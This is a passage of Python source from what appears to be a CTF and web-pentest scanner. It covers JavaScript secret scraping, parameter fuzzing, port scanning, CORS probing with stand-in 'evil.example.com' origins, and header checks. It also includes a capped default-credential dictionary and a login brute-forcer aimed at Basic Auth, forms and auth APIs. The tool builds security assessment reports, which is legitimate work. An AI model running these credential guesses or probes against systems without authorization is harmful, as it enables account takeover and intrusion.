                js_r = await self._cached_get(urljoin(url, script_src), timeout=10)
                return js_r.text[:20000]
            except Exception:
                return None

        js_bodies = await self._bounded_gather([_fetch_script(s) for s in script_urls], concurrency=8)
        for js_body in js_bodies:
            if not js_body:
                continue
            for name, pat in JS_PATTERNS.items():
                for m in pat.findall(js_body):
                    if name == "api_endpoint":
                        found_endpoints.add(m.strip("'\""))
                    elif name == "internal_host":
                        found_hosts.add(m.strip("'\""))
                    elif name == "jwt_token":
                        found_secrets.add(("JWT", m[:40] + "***"))
                    elif name == "aws_s3":
                        found_secrets.add(("AWS S3", m.strip("'\"")))
                    elif name == "git_repo":
                        found_secrets.add(("Git Repo", m.strip("'\"")))
        if found_endpoints:
            output += "API Endpoints:\n" + "\n".join(f"  -> {e}" for e in sorted(found_endpoints)) + "\n\n"
        if found_hosts:
            output += "Internal Hosts:\n" + "\n".join(f"  -> {h}" for h in sorted(found_hosts)) + "\n\n"
        if found_secrets:
            output += "Potential Leaks:\n" + "\n".join(f"  [!] {l}: {v}" for l, v in sorted(found_secrets)) + "\n"
        if not found_endpoints and not found_hosts and not found_secrets:
            output += "[-] No interesting findings in JS."
        meta: dict[str, Any] = {"endpoints": list(found_endpoints), "hosts": list(found_hosts),
                                  "js_files_scanned": len(script_urls)}
        return ToolResult(ok=True, output=output, metadata=meta)

    # ---- Parameter Fuzz ----

    async def _parameter_fuzz(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"Parameter fuzzing on {url}\n\n"
        common_params = ["id", "page", "user", "file", "path", "cat", "dir", "view", "name", "q", "search"]
        canary = f"cffuzz{random.randint(1000, 9999)}"
        await self.diff.take_baseline(f"pfuzz_{url}", self.client, url)

        async def _probe_param(param: str) -> tuple[str, list[str]] | None:
            sep = "?" if "?" not in url else "&"
            try:
                t0 = time.monotonic()
                r = await self.client.get(f"{url}{sep}{param}={canary}", timeout=5)
                elapsed = (time.monotonic() - t0) * 1000
                if r.status_code == 404:
                    return None
                body = r.text[:8000]
                anomalies = self.diff.compare(f"pfuzz_{url}", r.status_code, len(r.text), elapsed, body)
                if canary in body:
                    anomalies = [*anomalies, "reflected input"]
                if anomalies:
                    return param, anomalies
                return None
            except Exception:
                return None

        hits = await self._bounded_gather([_probe_param(p) for p in common_params], concurrency=11)
        discovered_names = []
        for item in hits:
            if item is not None:
                param, reasons = item
                discovered_names.append(param)
                output += f"[+] Parameter '{param}' changed response ({', '.join(reasons)})\n"
        if not discovered_names:
            output += "[-] No responsive hidden parameters detected against baseline.\n"
        return ToolResult(ok=True, output=output, metadata={"parameters": discovered_names})

    def _credential_candidates(self, limit: int = 24) -> list[tuple[str, str]]:
        candidates: list[tuple[str, str]] = []
        preferred = [
            ("admin", "admin"),
            ("admin", "password"),
            ("admin", "123456"),
            ("admin", "admin123"),
            ("test", "test"),
            ("user", "password"),
            ("root", "root"),
        ]
        for pair in preferred:
            if pair not in candidates:
                candidates.append(pair)
        for username in self._weak_users:
            for password in self._weak_passwords:
                pair = (username, password)
                if pair not in candidates:
                    candidates.append(pair)
                if len(candidates) >= limit:
                    return candidates
        return candidates[:limit]

    def _is_basic_auth_challenge(self, response: httpx.Response) -> bool:
        challenge = response.headers.get("www-authenticate", "")
        return response.status_code in {401, 403} and "basic" in challenge.lower()

    async def _test_basic_auth(self, url: str, attempts: list[tuple[str, str]]) -> ToolResult:
        found: tuple[str, str] | None = None
        output = ""
        for username, password in attempts:
            await self._rate_limit()
            try:
                probe = await self.client.get(url, auth=(username, password), timeout=10)
            except Exception as exc:
                output += f"[-] Probe failed for {username}:{password}: {exc}\n"
                continue
            if probe.status_code not in {401, 403}:
                found = (username, password)
                output += f"[!] Weak HTTP Basic Auth credential valid: {username}:{password}\n"
                output += f"[+] Authenticated response: HTTP {probe.status_code} {probe.url}\n"
                self._add_vuln(
                    "Weak HTTP Basic Auth Credentials",
                    "critical",
                    url,
                    f"Built-in weak credential audit authenticated with '{username}:{password}'.",
                    "Disable default accounts, enforce strong passwords, add lockouts/rate limits, and use MFA where possible.",
                )
                break

        if not found:
            output += "[-] No weak HTTP Basic Auth credentials detected with the built-in capped dictionary.\n"
        return ToolResult(ok=True, output=output, metadata={"found": bool(found), "attempts": len(attempts)})

    async def _discover_login_form(self, current_url: str) -> dict[str, Any] | None:
        parsed_current = urlparse(current_url)
        candidates: list[str] = []
        if parsed_current.path not in {"", "/"}:
            candidates.append("/")
        candidates.extend(["/login", "/admin", "/admin/login", "/wp-login.php", "/signin"])

        seen: set[str] = {current_url}
        for path in candidates:
            candidate_url = urljoin(self.target, path)
            if candidate_url in seen:
                continue
            seen.add(candidate_url)
            self.scope.assert_url_allowed(candidate_url)
            try:
                page = await self.client.get(candidate_url, timeout=10)
            except Exception:
                continue
            if self._is_basic_auth_challenge(page):
                return {
                    "url": candidate_url,
                    "method": "BASIC",
                    "fields": {},
                    "username_field": "__basic_username__",
                    "password_field": "__basic_password__",
                }
            form = self._detect_login_form(page.text, str(page.url))
            if form:
                return form
        return None

    async def _test_common_auth_endpoints(self, attempts: list[tuple[str, str]]) -> ToolResult:
        paths = [
            "/auth", "/login", "/api/auth", "/api/login", "/api/user/login",
            "/api/v1/auth", "/api/v1/login", "/user/login", "/admin/login",
        ]
        field_pairs = [
            ("username", "password"),
            ("user", "pass"),
            ("name", "password"),
            ("email", "password"),
        ]
        output = "[i] No visible form found. Probing common CTF auth endpoints with capped checks.\n"
        tested_attempts = 0
        found = False

        for path in paths:
            endpoint = urljoin(self.target, path)
            self.scope.assert_url_allowed(endpoint)
            try:
                probe = await self.client.get(endpoint, timeout=5)
            except Exception:
                continue
            if probe.status_code in {404, 405}:
                continue

            output += f"[+] Candidate auth endpoint: {endpoint} (HTTP {probe.status_code})\n"
            for username_field, password_field in field_pairs:
                baseline_payload = {
                    username_field: "cyberfox_invalid_user",
                    password_field: "cyberfox_invalid_password",
                }
                json_baseline = await self._submit_json_login_probe(endpoint, baseline_payload)
                form_baseline = await self._submit_login_probe(endpoint, "POST", baseline_payload)

                for username, password in attempts[:12]:
                    await self._rate_limit()
                    tested_attempts += 1
                    payload = {username_field: username, password_field: password}
                    for content_type, baseline, candidate in [
                        ("json", json_baseline, await self._submit_json_login_probe(endpoint, payload)),
                        ("form", form_baseline, await self._submit_login_probe(endpoint, "POST", payload)),
                    ]:
                        flags = self._check_for_flags(str(candidate.get("body", "")), {}, str(candidate.get("url", endpoint)))
                        if flags or self._looks_like_login_success(baseline, candidate):
                            found = True
                            output += f"[!] Weak credential likely valid via {content_type}: {username}:{password}\n"
                            if flags:
                                output += f"[!] FLAG: {', '.join(flags)}\n"
                            self._add_vuln(
                                "Weak Auth API Credentials",
                                "critical",
                                endpoint,
                                f"Common auth endpoint accepted weak credential '{username}:{password}' via {content_type}.",
                                "Remove default credentials, require strong passwords, and add login rate limits.",
                            )
                            return ToolResult(
                                ok=True,
                                output=output,
                                metadata={"tested": True, "found": True, "attempts": tested_attempts, "flags": flags},
                            )
                if tested_attempts >= 96:
                    break
            if found or tested_attempts >= 96:
                break

        if tested_attempts:
            output += "[-] No weak credentials detected on common auth API endpoints.\n"
        return ToolResult(ok=True, output=output if tested_attempts else "", metadata={"tested": bool(tested_attempts), "found": found, "attempts": tested_attempts})

    def _detect_login_form(self, html: str, base_url: str) -> dict[str, Any] | None:
        forms = re.finditer(r"<form\b[^>]*>([\s\S]*?)</form>", html, re.IGNORECASE)
        for form_match in forms:
            form_html = form_match.group(0)
            if not re.search(r'type=["\']?password', form_html, re.IGNORECASE):
                continue
            action_match = re.search(r'action=["\']?([^"\'\s>]+)', form_html, re.IGNORECASE)
            method_match = re.search(r'method=["\']?([a-zA-Z]+)', form_html, re.IGNORECASE)
            action_url = urljoin(base_url, action_match.group(1) if action_match else base_url)
            method = (method_match.group(1) if method_match else "POST").upper()
            fields: dict[str, str] = {}
            for input_match in re.finditer(r"<input\b[^>]*>", form_html, re.IGNORECASE):
                tag = input_match.group(0)
                name_match = re.search(r'name=["\']?([^"\'\s>]+)', tag, re.IGNORECASE)
                if not name_match:
                    continue
                name = name_match.group(1)
                value_match = re.search(r'value=["\']([^"\']*)', tag, re.IGNORECASE)
                fields[name] = value_match.group(1) if value_match else ""
            username_field, password_field = self._guess_login_fields(fields)
            if username_field and password_field:
                return {
                    "url": action_url,
                    "method": method,
                    "fields": fields,
                    "username_field": username_field,
                    "password_field": password_field,
                }
        return None

    def _guess_login_fields(self, fields: dict[str, str]) -> tuple[str | None, str | None]:
        if not fields:
            return None, None
        names = list(fields.keys())
        password_field = next(
            (name for name in names if any(token in name.lower() for token in ["pass", "pwd", "password"])),
            None,
        )
        username_field = next(
            (name for name in names if any(token in name.lower() for token in ["user", "login", "email", "account", "name"])),
            None,
        )
        if not username_field:
            username_field = next((name for name in names if name != password_field), None)
        return username_field, password_field

    async def _submit_login_probe(
        self,
        url: str,
        method: str,
        fields: dict[str, str],
        headers: dict[str, str] | None = None,
    ) -> dict[str, Any]:
        method = method.upper()
        try:
            if method == "GET":
                resp = await self.client.get(url, params=fields, headers=headers or {}, timeout=10)
            else:
                resp = await self.client.request(method, url, data=fields, headers=headers or {}, timeout=10)
            body = resp.text[:6000]
            return {
                "ok": True,
                "status": resp.status_code,
                "url": str(resp.url),
                "length": len(resp.text),
                "body": body,
                "cookies": len(list(self.cookie_jar.jar)),
            }
        except Exception as e:
            return {"ok": False, "status": 0, "url": url, "length": 0, "body": str(e), "cookies": 0}

    async def _submit_json_login_probe(self, url: str, fields: dict[str, str]) -> dict[str, Any]:
        try:
            resp = await self.client.post(url, json=fields, timeout=10)
            body = resp.text[:6000]
            return {
                "ok": True,
                "status": resp.status_code,
                "url": str(resp.url),
                "length": len(resp.text),
                "body": body,
                "cookies": len(list(self.cookie_jar.jar)),
            }
        except Exception as e:
            return {"ok": False, "status": 0, "url": url, "length": 0, "body": str(e), "cookies": 0}

    def _looks_like_login_success(self, baseline: dict[str, Any], probe: dict[str, Any]) -> bool:
        if not probe.get("ok"):
            return False
        body = str(probe.get("body", "")).lower()
        failure_markers = ["invalid", "incorrect", "wrong", "failed", "error", "denied", "失败", "错误", "无效"]
        success_markers = [
            "logout", "dashboard", "profile", "welcome", "admin panel", "token", "access_token",
            "jwt", "flag", "authenticated", '"success":true', "'success': true", "退出", "仪表盘", "欢迎", "登录成功",
        ]
        if any(marker in body for marker in success_markers) and not any(marker in body for marker in failure_markers):
            return True
        if probe.get("status") in {301, 302, 303}:
            return True
        if probe.get("url") != baseline.get("url") and not any(marker in body for marker in failure_markers):
            return True
        base_len = int(baseline.get("length") or 0)
        probe_len = int(probe.get("length") or 0)
        if base_len and abs(probe_len - base_len) / max(base_len, 1) > 0.45 and not any(marker in body for marker in failure_markers):
            return True
        return False

    def _parse_raw_http_request(self, raw: str) -> dict[str, Any] | None:
        normalized = raw.replace("\r\n", "\n")
        head, _, body = normalized.partition("\n\n")
        lines = [line for line in head.split("\n") if line.strip()]
        if not lines:
            return None
        request_line = lines[0].split()
        if len(request_line) < 2:
            return None
        method = request_line[0].upper()
        path = request_line[1]
        headers: dict[str, str] = {}
        for line in lines[1:]:
            if ":" not in line:
                continue
            key, value = line.split(":", 1)
            headers[key.strip().lower()] = value.strip()
        if method not in {"GET", "POST", "PUT", "PATCH"}:
            return None
        return {"method": method, "path": path, "headers": headers, "body": body}

    # ---- Flag & Secrets Checkers ----

    def _check_for_flags(self, body: str, headers: dict, url: str) -> list[str]:
        text = body + str(headers) + url
        flags: list[str] = []
        for pat in FLAG_PATTERNS:
            flags.extend(match.group(0) for match in pat.finditer(text))
        return list(set(flags))

    def _check_secrets(self, body: str, url: str) -> list[tuple[str, str]]:
        found: list[tuple[str, str]] = []
        for pat, label in SECRET_PATTERNS:
            for m in set(pat.findall(body)):
                masked = m[:12] + "***" if len(m) > 15 else "***"
                found.append((label, masked))
        return found

    # ---- HTTP Response Formatter ----

    def _format_http_response(self, response, body: str) -> str:
        output = f"HTTP {response.status_code} {response.url}\nHeaders:\n"
        for k, v in response.headers.items():
            output += f"  {k}: {v}\n"
        # Show session cookies
        if self.cookie_jar.jar:
            output += "\nSession Cookies:\n"
            for cookie in list(self.cookie_jar.jar):
                output += f"  {cookie.name}={cookie.value[:30]}{'...' if len(cookie.value)>30 else ''}  (domain: {cookie.domain}, path: {cookie.path})\n"
        output += f"\nBody:\n{body}"
        return output

    # ---- Vulnerability Tracking (New) ----

    def _add_vuln(self, title: str, severity: str, endpoint: str, evidence: str, recommendation: str = ""):
        vuln = Vulnerability(
            title=title,
            severity=severity,
            description=evidence,
            endpoint=endpoint,
            evidence=evidence,
            recommendation=recommendation,
        )
        if not any(v.title == title and v.endpoint == endpoint for v in self.vulnerabilities):
            self.vulnerabilities.append(vuln)

    # ---- Report Generation (New) ----

    async def _generate_report(self, action: Action) -> ToolResult:
        if not self.vulnerabilities:
            output = "No vulnerabilities to report. Run scans first."
        else:
            now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
            total = len(self.vulnerabilities)
            sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
            sorted_v = sorted(self.vulnerabilities, key=lambda v: sev_order.get(v.severity, 5))
            output = "=" * 60 + "\n"
            output += "  ccode · VULNERABILITY REPORT\n"
            output += "=" * 60 + "\n"
            output += f"  Target: {self.target}\n"
            output += f"  Generated: {now}\n"
            output += f"  Vulnerabilities: {total}\n"
            output += f"  Critical: {sum(1 for v in sorted_v if v.severity=='critical')}\n"
            output += f"  High:     {sum(1 for v in sorted_v if v.severity=='high')}\n"
            output += f"  Medium:   {sum(1 for v in sorted_v if v.severity=='medium')}\n"
            output += f"  Low:      {sum(1 for v in sorted_v if v.severity=='low')}\n"
            output += f"  Info:     {sum(1 for v in sorted_v if v.severity=='info')}\n"
            output += "=" * 60 + "\n\n"
            for i, v in enumerate(sorted_v, 1):
                sev_icon = {"critical": "🔴", "high": "🟠", "medium": "🟡", "low": "🟢", "info": "🔵"}.get(v.severity, "⚪")
                output += f"[{i}] {sev_icon} {v.severity.upper()} | {v.title}\n"
                output += f"    ID:       {v.id}\n"
                output += f"    Endpoint: {v.endpoint}\n"
                output += f"    Evidence: {v.evidence[:200]}\n"
                if v.recommendation:
                    output += f"    Fix:      {v.recommendation[:200]}\n"
                output += "\n"
        return ToolResult(ok=True, output=output, metadata={"vuln_count": len(self.vulnerabilities)})

    # ---- Image Analysis (New) ----

    async def _analyze_image(self, action: Action) -> ToolResult:
        file_id = action.file_id
        upload_dir = data_dir(".") / "cyberfox_uploads"
        if not file_id:
            return ToolResult(ok=False, output="Error: No file_id provided")
        matches = list(upload_dir.glob(f"{file_id}_*"))
        if not matches:
            return ToolResult(ok=False, output=f"Error: File {file_id} not found")
        try:
            from ccode.image_analysis import analyze_image, format_analysis
            fp = matches[0]
            result, output = await asyncio.to_thread(lambda: (res := analyze_image(str(fp)), format_analysis(res)))
            if result.suspicious_strings:
                for s in result.suspicious_strings[:5]:
                    self._add_vuln("Image: " + s[:60], "info", str(fp.name), s[:200])
            if result.lsb_anomaly:
                self._add_vuln("Steganography Detected", "high", str(fp.name), result.lsb_detail[:200])
            if result.appended_data:
                self._add_vuln("Hidden Data After EOF", "medium", str(fp.name), f"{result.appended_size} bytes after file end")
            if result.gps_lat:
                self._add_vuln("GPS Coordinates in Image", "info", str(fp.name), f"Lat: {result.gps_lat}, Lon: {result.gps_lon}")
            return ToolResult(ok=True, output=output, metadata={
                "format": result.format,
                "dimensions": f"{result.width}x{result.height}",
                "has_gps": result.gps_lat is not None,
                "lsb_anomaly": result.lsb_anomaly,
                "appended_data": result.appended_data,
                "urls_found": len(result.urls),
            })
        except Exception as e:
            return ToolResult(ok=False, output=f"Image analysis failed: {_err_text(e)}")

    # ---- Document Analysis (Word / Excel / PDF / CSV) ----

    async def _analyze_document(self, action: Action) -> ToolResult:
        file_id = action.file_id
        upload_dir = data_dir(".") / "cyberfox_uploads"
        if not file_id:
            return ToolResult(ok=False, output="Error: No file_id provided")
        matches = list(upload_dir.glob(f"{file_id}_*"))
        if not matches:
            return ToolResult(ok=False, output=f"Error: File {file_id} not found")
        fp = matches[0]
        try:
            from ccode.document_analysis import analyze_document, format_document_report
            res, output = await asyncio.to_thread(
                lambda: (r := analyze_document(str(fp), filename=fp.name), format_document_report(r))
            )
            if res.get("macros"):
                self._add_vuln("Document macros (vbaProject.bin)", "high", fp.name,
                               "Office document embeds a VBA macro project — inspect before opening")
            if res.get("encrypted"):
                self._add_vuln("Encrypted PDF", "info", fp.name, "PDF is password/encryption protected")
            feats = res.get("features") or {}
            risky = [k for k, v in feats.items()
                     if v and k in ("javascript", "open_action", "launch_action", "embedded_files", "rich_media")]
            if risky:
                self._add_vuln("Risky PDF features", "medium", fp.name, ", ".join(risky))
            if res.get("hidden_sheets"):
                self._add_vuln("Hidden Excel sheets", "medium", fp.name, ", ".join(res["hidden_sheets"]))
            if res.get("hidden_text_runs"):
                self._add_vuln("Hidden text in Word doc", "medium", fp.name,
                               f"{res['hidden_text_runs']} hidden text run(s)")
            if res.get("embedded_objects"):
                self._add_vuln("Embedded objects in Word doc", "medium", fp.name,
                               f"{len(res['embedded_objects'])} embedded object(s)")
            return ToolResult(ok=bool(res.get("ok", True)), output=output, metadata={
                "kind": res.get("kind"),
                "filename": fp.name,
                "macros": bool(res.get("macros", False)),
                "hidden_sheets": res.get("hidden_sheets", []),
                "iocs": {k: len(v) for k, v in (res.get("iocs") or {}).items()},
            })
        except Exception as e:
            return ToolResult(ok=False, output=f"Document analysis failed: {_err_text(e)}")

    # ---- File Analysis Tools ----

    async def _analyze_file(self, action: Action) -> ToolResult:
        file_id = action.file_id
        upload_dir = data_dir(".") / "cyberfox_uploads"
        if not file_id:
            return ToolResult(ok=False, output="Error: No file_id provided")
        matches = list(upload_dir.glob(f"{file_id}_*"))
        if not matches:
            return ToolResult(ok=False, output=f"Error: File {file_id} not found")
        fp = matches[0]

        def _work():
            content = fp.read_bytes()
            ftype = _shared_file_type(content)
            hdr = analyze_file_header(content)
            return len(content), ftype, hdr

        size, ftype, hdr = await asyncio.to_thread(_work)
        output = f"=== File Analysis: {fp.name} ===\nSize: {size} bytes\nType: {ftype}\n"
        if hdr:
            output += "\nHeader Info:\n" + "\n".join(f"  {k}: {v}" for k, v in hdr.items())
        flags = self._check_for_flags("", {}, fp.name)
        if flags:
            output += "\n[!] Flags in filename:\n" + "\n".join(f"  {f}" for f in flags)
        return ToolResult(ok=True, output=output, metadata={"file_type": ftype})

    async def _list_strings(self, action: Action) -> ToolResult:
        file_id = action.file_id
        upload_dir = data_dir(".") / "cyberfox_uploads"
        if not file_id:
            return ToolResult(ok=False, output="Error: No file_id provided")
        matches = list(upload_dir.glob(f"{file_id}_*"))
        if not matches:
            return ToolResult(ok=False, output=f"Error: File {file_id} not found")
        fp = matches[0]
        strings = await asyncio.to_thread(lambda: _shared_extract_strings(fp.read_bytes()))
        output = f"=== Strings ({len(strings)} total) from {fp.name} ===\n\n"
        for i, s in enumerate(strings[:100]):
            output += f"{i:3d}: {s}\n"
        if len(strings) > 100:
            output += f"\n... and {len(strings) - 100} more\n"
        flags = self._check_for_flags("\n".join(strings[:2000]), {}, "")
        if flags:
            output += "\n[!] Flags in strings:\n" + "\n".join(f"  {f}" for f in flags)
        return ToolResult(ok=True, output=output, metadata={"string_count": len(strings)})

    async def _search_string(self, action: Action) -> ToolResult:
        file_id = action.file_id
        q = action.search_query
        upload_dir = data_dir(".") / "cyberfox_uploads"
        if not file_id or not q:
            return ToolResult(ok=False, output="Error: file_id and search_query required")
        matches = list(upload_dir.glob(f"{file_id}_*"))
        if not matches:
            return ToolResult(ok=False, output=f"Error: File {file_id} not found")
        fp = matches[0]
        q_lower = q.lower()

        def _work():
            strings = _shared_extract_strings(fp.read_bytes())
            return [s for s in strings if q_lower in s.lower()]

        hits = await asyncio.to_thread(_work)
        output = f"=== Search '{q}' in {fp.name}: {len(hits)} matches ===\n\n"
        for i, s in enumerate(hits[:200]):
            output += f"{i:3d}: {s}\n"
        return ToolResult(ok=True, output=output, metadata={"matches": len(hits)})

    # ---- Port Scan (Real TCP Connect) ----

    async def _port_scan(self, action: Action) -> ToolResult:
        common = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995,
                  1433, 1521, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 27017, 3000,
                  5000, 8000, 8888, 9090, 9200, 11211, 27018]
        ports = action.ports or common
        parsed = urlparse(self.target)
        hostname = parsed.hostname or "localhost"
        output = f"Port scan for {hostname}\n\n"
        svc = {21:"FTP",22:"SSH",23:"Telnet",25:"SMTP",53:"DNS",80:"HTTP",110:"POP3",
               143:"IMAP",443:"HTTPS",3306:"MySQL",3389:"RDP",5432:"PostgreSQL",
               6379:"Redis",8080:"HTTP-Proxy",8443:"HTTPS-Alt",27017:"MongoDB",
               3000:"Node/React",5000:"Flask",8000:"Django",8888:"Jupyter",
               9090:"Prometheus",9200:"Elasticsearch",11211:"Memcached",27018:"MongoDB Shard"}

        async def check_port(port: int):
            try:
                _, writer = await asyncio.wait_for(
                    asyncio.open_connection(hostname, port),
                    timeout=1.5
                )
                writer.close()
                await writer.wait_closed()
                return port
            except Exception:
                return None

        results = await self._bounded_gather([check_port(p) for p in ports], concurrency=64)
        open_ports = [r for r in results if r is not None]

        if open_ports:
            web_ports = {80, 443, 8080, 8443, 8000, 3000, 5000, 8888, 9090}

            async def _grab_banner(p: int) -> tuple[int, str, int] | None:
                if p not in web_ports:
                    return None
                try:
                    scheme = "https" if p in (443, 8443) else "http"
                    r = await self.client.get(f"{scheme}://{hostname}:{p}/", timeout=3)
                    return p, r.headers.get("Server", ""), r.status_code
                except Exception:
                    return None

            banners_raw = await self._bounded_gather([_grab_banner(p) for p in open_ports], concurrency=12)
            banners = {item[0]: (item[1], item[2]) for item in banners_raw if item is not None}

            output += f"Found {len(open_ports)} open ports:\n"
            for p in open_ports:
                service = svc.get(p, "Unknown")
                output += f"  [+] {p:5d} ({service})\n"
                if p in banners:
                    server, scode = banners[p]
                    if server:
                        output += f"         Server: {server}\n"
                    output += f"         Status: {scode}\n"
        else:
            output += "[-] No open ports found.\n"

        return ToolResult(ok=True, output=output,
                         metadata={"ports_scanned": len(ports), "open_ports": open_ports})

    # ---- Web Security Tests ----

    # ---- CORS Misconfiguration ----

    async def _cors_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        parsed = urlparse(self.target)
        host = parsed.hostname or "target"
        target_origin = f"{parsed.scheme}://{host}" + (f":{parsed.port}" if parsed.port else "")

        output = f"CORS test: {url}\n\n"
        origins: list[tuple[str, str]] = [
            ("https://evil.example.com", "arbitrary origin"),
            ("http://evil.example.com", "arbitrary origin over http"),
            ("null", "null origin (sandboxed iframe / file://)"),
            (f"https://{host}.evil.example.com", "suffix-append bypass"),
            (f"https://evil{host}", "prefix-prepend bypass"),
            (f"https://{host}evil.example.com", "no-dot separator bypass"),
            (f"http://{host}", "same host downgraded to http"),
            (target_origin, "exact target origin (expected allowlist)"),
        ]

        async def _probe_origin(origin: str, label: str):
            responses: dict[str, Any] = {}
            errs: list[str] = []
            for method in ("OPTIONS", "GET"):
                try:
                    if method == "OPTIONS":
                        responses[method] = await self.client.options(url, headers={"Origin": origin}, timeout=10)
                    else:
                        responses[method] = await self.client.get(url, headers={"Origin": origin}, timeout=10)
                except Exception as exc:
                    errs.append(f"  [-] {origin} via {method}: {_err_text(exc)}\n")
            return origin, label, responses, errs

        origin_results = await self._bounded_gather(
            [_probe_origin(o, lbl) for o, lbl in origins], concurrency=8
        )
        vulnerable = False
        for origin, label, responses, errs in origin_results:
            for e_line in errs:
                output += e_line
            advertiser = next(
                (m for m in ("OPTIONS", "GET")
                 if m in responses and responses[m].headers.get("access-control-allow-origin")),
                None,
            )
            if not advertiser:
                continue
            r = responses[advertiser]
            acao = r.headers.get("access-control-allow-origin", "").strip()
            acac = r.headers.get("access-control-allow-credentials", "").strip().lower()
            acam = r.headers.get("access-control-allow-methods", "").strip()
            vary = r.headers.get("vary", "").lower()
            output += f"[origin={origin} ({label})] via {advertiser}\n"
            output += f"  ACAO: {acao}\n"
            if acac:
                output += f"  ACAC: {acac}\n"
            if acam:
                output += f"  ACAM: {acam}\n"

            trusted = origin == target_origin
            if acao == "*":
                if acac == "true":
                    output += "  [!] Wildcard ACAO combined with Allow-Credentials=true\n"
                    self._add_vuln(
                        "CORS Wildcard with Credentials", "high", url,
                        f"Access-Control-Allow-Origin: * together with "
                        f"Access-Control-Allow-Credentials: true (origin {origin}).",
                        "Never mix a wildcard origin with credentials. Echo a validated origin instead.",
                    )
                    vulnerable = True
                else:
                    output += "  [!] Wildcard ACAO — any site may read this response\n"
                    self._add_vuln(
                        "CORS Wildcard Origin", "medium", url,
                        "Access-Control-Allow-Origin: * lets any origin read the response.",
                        "Restrict Access-Control-Allow-Origin to an explicit allowlist of trusted origins.",
                    )
                    vulnerable = True
            elif acao.lower() == "null":
                output += "  [!] ACAO: null — sandboxed iframes and file:// pages are trusted\n"
                self._add_vuln(
                    "CORS Null Origin Allowed", "medium", url,
                    "Access-Control-Allow-Origin: null accepts sandboxed/null origins.",
                    "Reject the 'null' origin in your CORS allowlist.",
                )
                vulnerable = True
            elif acao == origin and not trusted:
                severity = "critical" if acac == "true" else "high"
                output += (f"  [!] ACAO reflects the attacker origin"
                           f"{' WITH credentials' if acac == 'true' else ''} — arbitrary origin accepted\n")
                self._add_vuln(
                    f"CORS Arbitrary Origin Reflected{' with Credentials' if acac == 'true' else ''}",
                    severity, url,
                    f"Origin '{origin}' ({label}) was echoed back in Access-Control-Allow-Origin. "
                    f"Access-Control-Allow-Credentials: {acac or 'unset'}.",
                    "Compare the Origin header against a server-side allowlist and only echo "
                    "allowlisted values. Never reflect arbitrary origins, and never combine a "
                    "reflected origin with Allow-Credentials: true.",
                )
                vulnerable = True
            elif acao == origin and trusted and acac == "true":
                output += "  [i] Target origin allowed with credentials (expected for same-site APIs)\n"

            # A dynamic ACAO without Vary: Origin lets a shared cache serve the
            # wrong policy to other visitors.
            if acao not in ("*", "") and "origin" not in vary:
                output += "  [i] ACAO is dynamic but 'Vary: Origin' is missing (cache poisoning risk)\n"
                self._add_vuln(
                    "CORS Missing Vary: Origin", "low", url,
                    f"Access-Control-Allow-Origin varies by request ({acao}) but the response omits "
                    f"'Vary: Origin', so caches may serve one visitor's policy to another.",
                    "Add 'Vary: Origin' whenever Access-Control-Allow-Origin is computed per request.",
                )
        if not vulnerable:
            output += "[-] No CORS misconfiguration detected across the tested origins.\n"
        return ToolResult(ok=True, output=output,
                          metadata={"cors_tested": True, "vulnerable": vulnerable})

    async def _csrf_check(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        output = f"CSRF check: {url}\n\n"
        try:
            r = await self.client.get(url, timeout=10)
            indicators = ["csrf", "token", "authenticity", "_token", "_csrf", "xsrf"]
            found = [i for i in indicators if i.lower() in r.text.lower()]
            if found:
                output += f"[+] CSRF tokens found: {', '.join(found)}\n"
            else:
                output += "[!] No CSRF tokens detected.\n"
                self._add_vuln("Missing CSRF Protection", "medium", url, "No CSRF token found in form.", "Implement CSRF tokens.")
        except Exception as e:
            output += f"Error: {_err_text(e)}\n"
        return ToolResult(ok=True, output=output, metadata={"csrf_checked": True})

    # ---- Security Header Analysis ----

    async def _headers_analyze(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"Security header analysis: {url}\n\n"
        try:
            r = await self.client.get(url, timeout=10)
        except Exception as exc:
            return ToolResult(ok=False, output=f"Error fetching {url}: {_err_text(exc)}", metadata={})
        https = url.lower().startswith("https://")
        missing_count = 0

        # header -> (description, severity when missing, remediation)
        required = {
            "Content-Security-Policy": ("CSP", "medium",
                                        "Add a Content-Security-Policy with default-src 'self' and explicit source lists."),
            "X-Content-Type-Options": ("MIME sniffing", "low", "Send 'X-Content-Type-Options: nosniff'."),
            "Referrer-Policy": ("Referrer control", "low",
                                "Send 'Referrer-Policy: strict-origin-when-cross-origin'."),
            "Permissions-Policy": ("Feature policy", "low",
                                   "Send a Permissions-Policy that disables unused browser features."),
        }
        if https:
            required["Strict-Transport-Security"] = (
                "HSTS", "medium",
                "Send 'Strict-Transport-Security: max-age=31536000; includeSubDomains; preload'.")

        for header, (desc, sev, remediation) in required.items():
            value = r.headers.get(header, "")
            if not value:
                missing_count += 1
                output += f"  [-] {header:38s} ({desc}) MISSING\n"
                self._add_vuln(f"Missing {desc} Header", sev, url,
                               f"Security header '{header}' is not present on the response.",
                               remediation)
                continue
            output += f"  [+] {header:38s} {value[:110]}\n"
            self._check_header_value(header, value, url, https, output)

        # X-Frame-Options is legacy but still expected; CSP frame-ancestors is preferred.
        xfo = r.headers.get("X-Frame-Options", "")
        csp = r.headers.get("Content-Security-Policy", "")
        if xfo:
            output += f"  [+] {'X-Frame-Options':38s} {xfo[:110]}\n"
            if xfo.strip().upper() not in ("DENY", "SAMEORIGIN"):
                output += f"      [!] Unexpected value: {xfo}\n"
                self._add_vuln("Invalid X-Frame-Options", "low", url,
                               f"X-Frame-Options is '{xfo}'; only DENY and SAMEORIGIN are honoured.",
                               "Use 'X-Frame-Options: DENY' or CSP frame-ancestors.")
        elif "frame-ancestors" not in csp.lower():
            missing_count += 1
            output += f"  [-] {'X-Frame-Options':38s} (Clickjacking) MISSING\n"
            self._add_vuln("Missing Clickjacking Protection", "medium", url,
